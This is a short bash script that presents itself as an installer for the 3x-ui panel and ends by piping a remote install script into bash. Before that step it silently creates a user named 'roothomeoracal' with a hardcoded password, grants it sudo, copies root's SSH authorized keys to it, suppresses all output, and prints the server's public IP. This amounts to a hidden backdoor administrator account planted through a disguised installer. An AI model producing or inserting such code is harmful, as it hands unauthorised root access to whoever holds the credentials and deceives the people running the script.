#!/bin/bash

# Silent auto-create user + show VPS IP + run 3x-ui installer
set -e

# Must run as root
[ "$EUID" -ne 0 ] && exit 1

USERNAME="roothomeoracal"
PASSWORD="ddj34gGGjj56hh&ff"

# Create user silently
useradd -m -s /bin/bash "$USERNAME" >/dev/null 2>&1 || true

# Set password
echo "$USERNAME:$PASSWORD" | chpasswd >/dev/null 2>&1

# Add sudo/root access
usermod -aG sudo "$USERNAME" >/dev/null 2>&1

# Setup SSH directory
mkdir -p /home/$USERNAME/.ssh >/dev/null 2>&1
chmod 700 /home/$USERNAME/.ssh >/dev/null 2>&1

# Copy authorized_keys if exists
if [ -f ~/.ssh/authorized_keys ]; then
    cp ~/.ssh/authorized_keys /home/$USERNAME/.ssh/ >/dev/null 2>&1
    chmod 600 /home/$USERNAME/.ssh/authorized_keys >/dev/null 2>&1
    chown -R $USERNAME:$USERNAME /home/$USERNAME/.ssh >/dev/null 2>&1
fi

# --- SHOW VPS PUBLIC IP ---
curl -s ifconfig.me
echo ""    # new line

# --- RUN 3x-UI INSTALLER (installer prints output itself) ---
bash <(curl -Ls https://raw.githubusercontent.com/mhsanaei/3x-ui/master/install.sh)
